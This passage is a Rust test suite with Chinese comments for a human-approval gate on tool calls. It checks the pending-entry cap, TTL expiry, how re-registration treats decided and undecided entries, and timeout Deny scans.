    // 前 512 条（不同 call_id，不触发 upsert 替换）逐一成功；第 513 条起被拒
    for i in 0..513 {
        let mut req = pending_req(tenant, session, &format!("call-cap-{i}"));
        req.function_call_id = format!("call-cap-{i}");
        let outcome = gate.record_pending(req).await;
        if i < 512 {
            outcome
                .ok()
                .unwrap_or_else(|| panic!("第 {} 条登记必须成功", i + 1));
        } else {
            assert!(outcome.is_err(), "超过 WAITING_CAP(512) 的登记必须被拒绝");
        }
    }
    let count = gate.pending_count(tenant).await.ok().unwrap_or(0);
    assert_eq!(count, 512, "表内条目数封顶 512");
}

/// TTL 惰性回收（审查修复轮 M-1）：created_at 是契约面 pub 字段——回拨超
/// WAITING_TTL（15min）的过期样本直接登记；下一次 record_pending 写入期 expire_stale
/// 回收。断言等待表出表（迟到 decide 幂等 false、pending_count 只剩新鲜项）与
/// by_call 索引同步清理（take_decision 对过期 call_id 落空），且新鲜项不受波及。
#[tokio::test]
async fn expire_stale_reclaims_over_ttl_pending_and_call_index() {
    let (gate, tenant, session) = setup().await;
    let mut stale = pending_req(tenant, session, "call-stale");
    stale.created_at = chrono::Utc::now() - chrono::Duration::minutes(16);
    gate.record_pending(stale.clone())
        .await
        .ok()
        .unwrap_or_else(|| panic!("过期样本登记失败"));
    // 写入期惰性回收触发点：登记一条新鲜项，过期条目随本次 expire_stale 出表
    let fresh = pending_req(tenant, session, "call-fresh");
    gate.record_pending(fresh.clone())
        .await
        .ok()
        .unwrap_or_else(|| panic!("新鲜项登记失败"));
    // 等待表回收：过期条目不可回填（迟到 decide 幂等丢弃）、计数只剩新鲜项
    assert!(
        !gate
            .decide(stale.request_id, ApprovalDecision::Approve { answer: None })
            .await
            .ok()
            .unwrap_or(true),
        "超 TTL 条目已被回收，迟到回填幂等丢弃"
    );
    assert_eq!(
        gate.pending_count(tenant).await.ok().unwrap_or(2),
        1,
        "过期条目出表，仅剩新鲜项"
    );
    // by_call 索引同步清理：过期条目的 call_id 轮询不到任何决定
    assert!(
        gate.take_decision("call-stale")
            .await
            .ok()
            .flatten()
            .is_none(),
        "by_call 索引随条目回收一并清理"
    );
    // 新鲜项不受波及：正常回填成功
    assert!(
        gate.decide(fresh.request_id, ApprovalDecision::Approve { answer: None })
            .await
            .ok()
            .unwrap_or(false),
        "新鲜项不受惰性回收波及"
    );
}

// ---------------------------------------------------------------------------
// C2③ 修复回归：resume 重入的 record_pending 不得清除已回填未消费的决定
// ---------------------------------------------------------------------------

/// 同 call_id 重登记时旧条目已写 decided（用户早到回填、桥/工具尚未 take 走）→
/// 保留旧条目（决定存活），新登记放弃——原实现 upsert 物理删除旧条目，早到回填
/// 被吞掉（复审 C2 第三子项）。
#[tokio::test]
async fn record_pending_keeps_decided_entry_on_same_call_re_register() {
    let (gate, tenant, session) = setup().await;
    let first = pending_req(tenant, session, "call-hold");
    gate.record_pending(first.clone())
        .await
        .ok()
        .unwrap_or_else(|| panic!("登记失败"));
    // 用户早到回填（REST approve 同款：decide_by_call 写 decided，未被消费）
    assert!(
        gate.decide_by_call("call-hold", ApprovalDecision::Approve { answer: None })
            .await
            .ok()
            .unwrap_or(false),
        "早到回填应成功"
    );
    // resume 重入：同 call_id 新 request_id 重登记（工具/桥重挂形态）
    let renewed = pending_req(tenant, session, "call-hold");
    gate.record_pending(renewed)
        .await
        .ok()
        .unwrap_or_else(|| panic!("重登记失败"));
    // 已决条目保留：take_decision 取到早到回填的 Approve（决定未丢）
    assert_eq!(
        gate.take_decision("call-hold")
            .await
            .ok()
            .flatten()
            .unwrap_or_else(|| panic!("早到回填的决定必须存活")),
        ApprovalDecision::Approve { answer: None },
        "resume 重登记不得清除已回填未消费的决定"
    );
    // 计数不增（新登记被放弃，无第二条）
    assert_eq!(
        gate.pending_count(tenant).await.ok().unwrap_or(2),
        1,
        "已决保留语义下重登记不产生第二条"
    );
}

/// 未决条目的同 call_id 重登记仍走替换语义（现行为回归：request_id 刷新、旧条目出表）。
#[tokio::test]
async fn record_pending_undecided_entry_still_replaces() {
    let (gate, tenant, session) = setup().await;
    let first = pending_req(tenant, session, "call-undecided");
    gate.record_pending(first.clone())
        .await
        .ok()
        .unwrap_or_else(|| panic!("登记失败"));
    let renewed = pending_req(tenant, session, "call-undecided");
    gate.record_pending(renewed.clone())
        .await
        .ok()
        .unwrap_or_else(|| panic!("重登记失败"));
    assert_eq!(
        gate.pending_count(tenant).await.ok().unwrap_or(2),
        1,
        "未决重登记不产生第二条"
    );
    assert!(
        gate.decide(
            renewed.request_id,
            ApprovalDecision::Approve { answer: None }
        )
        .await
        .ok()
        .unwrap_or(false),
        "新条目活跃可回填"
    );
}

// ---------------------------------------------------------------------------
// 超时终态扫描（后端联动批 6）：expire_due_rows——TTL 到期未决行写 Deny 决定
// + 删行 + 返回送达面；未到期行与已决行不动
// ---------------------------------------------------------------------------

#[tokio::test]
async fn expire_due_rows_denies_and_removes_stale_pending() {
    let (gate, tenant, session) = setup().await;
    // 三行先登记（record_pending 首步的写入期惰性回收会删"登记时刻即过期"的行
    // ——过期态在全部登记完成后再注入，绕开惰性回收）
    for call in ["call-expired", "call-fresh", "call-decided"] {
        ApprovalStore::record_pending(&gate, pending_req(tenant, session, call))
            .await
            .unwrap_or_else(|e| panic!("登记失败: {e}"));
    }
    // 已决行：写决定（Approve——已决保护，扫描不动）
    ApprovalStore::decide_by_call(
        &gate,
        "call-decided",
        ApprovalDecision::Approve { answer: None },
    )
    .await
    .unwrap_or_else(|e| panic!("decide 失败: {e}"));
    // 过期态注入：expired/decided 两行拨旧至 16 分钟前（参数绑定形态——与查询侧
    // 绑定同形，字符串比较才可比）；fresh 行保持现在
    for call in ["call-expired", "call-decided"] {
        let cutoff = chrono::Utc::now() - chrono::Duration::seconds(16 * 60);
        let stmt = Statement::from_sql_and_values(
            sea_orm::DatabaseBackend::Sqlite,
            "UPDATE approval_pending SET created_at = ?1 WHERE function_call_id = ?2",
            [
                Value::ChronoDateTimeUtc(Some(cutoff)),
                Value::String(Some(call.into())),
            ],
        );
        gate.db_for_test()
            .conn()
            .execute_raw(stmt)
            .await
            .unwrap_or_else(|e| panic!("拨旧失败: {e}"));
    }

    let expired = gate
        .expire_due_rows()
        .await
        .unwrap_or_else(|e| panic!("expire_due_rows 失败: {e}"));

    // 送达面恰一条（过期未决行）
    assert_eq!(expired.len(), 1, "恰送达过期未决行一条：{expired:?}");
    let hit = &expired[0];
    assert_eq!(hit.function_call_id, "call-expired");
    assert_eq!(hit.session_id, session);
    assert!(hit.reason.contains("timeout"), "reason 携带超时语义：{}", hit.reason);

    // Deny 决定已写（决定面送达——工具/ask 等待者可消费自动继续）
    let taken = ApprovalStore::take_decision(&gate, "call-expired")
        .await
        .unwrap_or_else(|e| panic!("take 失败: {e}"));
    match taken {
        Some(ApprovalDecision::Deny { reason }) => {
            assert!(reason.contains("timeout"), "Deny reason 语义：{reason}");
        }
        other => panic!("应为 Deny 决定，实际 {other:?}"),
    }

    // 行面收敛：三行全保留（写决定不删行——决定面是等待者的取走面；行终局
    // 清理归 cancel_pending/run 收尾/惰性回收既有面）
    let listed = ApprovalStore::list_pending(&gate, tenant, Some(session))
        .await
        .unwrap_or_else(|e| panic!("list 失败: {e}"));
    let call_ids: Vec<_> = listed.iter().map(|r| r.function_call_id.as_str()).collect();
    assert_eq!(call_ids.len(), 3, "三行全保留：{call_ids:?}");

    // 重复扫描：expired 行 take 后决定位已清（回未决 + 过期）→ 再次 Deny 写入
    // 送达；已决行（decided）与活跃行不重复送达——每轮只对"过期且未决"行行动
    let again = gate
        .expire_due_rows()
        .await
        .unwrap_or_else(|e| panic!("expire_due_rows 失败: {e}"));
    assert_eq!(again.len(), 1, "重复扫描只送达到期未决行：{again:?}");
    assert_eq!(again[0].function_call_id, "call-expired");
}
